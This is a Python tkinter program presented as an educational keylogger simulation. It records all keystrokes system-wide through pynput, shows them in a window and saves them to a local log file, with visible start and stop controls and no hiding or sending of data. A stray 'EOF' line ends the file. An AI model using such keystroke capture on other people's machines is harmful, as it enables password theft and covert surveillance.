import tkinter as tk
from tkinter import scrolledtext, messagebox
from pynput import keyboard
from datetime import datetime
import os
import threading

class KeyloggerGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("Keylogger Simulation - Educational Tool")
        self.root.geometry("700x500")
        self.root.resizable(True, True)
        
        self.is_logging = False
        self.listener = None
        self.log_file = None
        
        self.setup_ui()
    
    def setup_ui(self):
        """Set up the GUI interface"""
        # Title
        title_frame = tk.Frame(self.root, bg="#2c3e50", height=60)
        title_frame.pack(fill=tk.X)
        
        title_label = tk.Label(
            title_frame, 
            text="🔐 Keylogger Simulation",
            font=("Arial", 18, "bold"),
            bg="#2c3e50",
            fg="white"
        )
        title_label.pack(pady=15)
        
        # Warning label
        warning_label = tk.Label(
            self.root,
            text="⚠️ Educational Purpose Only - Use Responsibly ⚠️",
            font=("Arial", 10),
            fg="red"
        )
        warning_label.pack(pady=5)
        
        # Status
        self.status_label = tk.Label(
            self.root,
            text="Status: Stopped",
            font=("Arial", 11, "bold"),
            fg="red"
        )
        self. status_label.pack(pady=5)
        
        # Control buttons
        button_frame = tk.Frame(self.root)
        button_frame.pack(pady=10)
        
        self.start_button = tk.Button(
            button_frame,
            text="▶ Start Logging",
            command=self.start_logging,
            bg="#27ae60",
            fg="white",
            font=("Arial", 11, "bold"),
            width=15,
            height=2
        )
        self.start_button. grid(row=0, column=0, padx=10)
        
        self.stop_button = tk.Button(
            button_frame,
            text="⏹ Stop Logging",
            command=self.stop_logging,
            bg="#e74c3c",
            fg="white",
            font=("Arial", 11, "bold"),
            width=15,
            height=2,
            state=tk.DISABLED
        )
        self.stop_button.grid(row=0, column=1, padx=10)
        
        self.clear_button = tk.Button(
            button_frame,
            text="🗑 Clear Display",
            command=self.clear_display,
            bg="#95a5a6",
            fg="white",
            font=("Arial", 11, "bold"),
            width=15,
            height=2
        )
        self.clear_button.grid(row=0, column=2, padx=10)
        
        # Log display
        log_label = tk.Label(
            self.root,
            text="Keystroke Log:",
            font=("Arial", 10, "bold")
        )
        log_label.pack(pady=(10, 0))
        
        self.log_display = scrolledtext.ScrolledText(
            self.root,
            width=80,
            height=15,
            font=("Courier", 9),
            bg="#ecf0f1",
            fg="#2c3e50"
        )
        self.log_display.pack(padx=20, pady=10, fill=tk.BOTH, expand=True)
        
        # File info
        self.file_label = tk.Label(
            self.root,
            text="Log file: Not started",
            font=("Arial", 9),
            fg="gray"
        )
        self.file_label.pack(pady=5)
    
    def setup_log_file(self):
        """Create log file with timestamp"""
        if not os.path. exists('logs'):
            os. makedirs('logs')
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.log_file = f"logs/keylog_gui_{timestamp}.txt"
        
        with open(self.log_file, 'w') as f:
            f.write(f"Keylogger Started: {datetime. now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f. write("=" * 50 + "\n\n")
        
        self.file_label.config(text=f"Log file: {self.log_file}")
    
    def on_press(self, key):
        """Handle key press events"""
        if not self.is_logging:
            return False
        
        timestamp = datetime. now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
        
        try:
            key_str = key.char
            log_entry = f"[{timestamp}] Key: {key_str}"
        except AttributeError:
            key_str = str(key).replace("Key.", "")
            log_entry = f"[{timestamp}] Special: {key_str}"

        # Update GUI
        self.log_display. insert(tk.END, log_entry + "\n")
        self.log_display.see(tk.END)

        # Write to file
        with open(self.log_file, 'a') as f:
            f. write(log_entry + "\n")

    def start_logging(self):
        """Start the keylogger"""
        self.is_logging = True
        self.setup_log_file()

        # Update UI
        self.status_label. config(text="Status: Logging Active", fg="green")
        self. start_button.config(state=tk.DISABLED)
        self.stop_button.config(state=tk.NORMAL)
        self.log_display.insert(tk.END, "=" * 60 + "\n")
        self.log_display. insert(tk.END, "Keylogger Started - Type something to see it logged!\n")
        self. log_display.insert(tk.END, "=" * 60 + "\n\n")

        # Start listener in separate thread
        def start_listener():
            self. listener = keyboard.Listener(on_press=self.on_press)
            self.listener.start()

        threading.Thread(target=start_listener, daemon=True).start()

    def stop_logging(self):
        """Stop the keylogger"""
        self.is_logging = False

        if self.listener:
            self. listener.stop()

        # Update UI
        self.status_label.config(text="Status: Stopped", fg="red")
        self.start_button. config(state=tk.NORMAL)
        self.stop_button.config(state=tk. DISABLED)

        self. log_display.insert(tk. END, "\n" + "=" * 60 + "\n")
        self.log_display.insert(tk.END, f"Keylogger Stopped - Log saved to: {self.log_file}\n")
        self.log_display.insert(tk.END, "=" * 60 + "\n")

    def clear_display(self):
        """Clear the log display"""
        self.log_display.delete(1.0, tk.END)

def main():
    """Main function"""
    root = tk. Tk()
    app = KeyloggerGUI(root)
    root.mainloop()

if __name__ == "__main__":
    main()
EOF
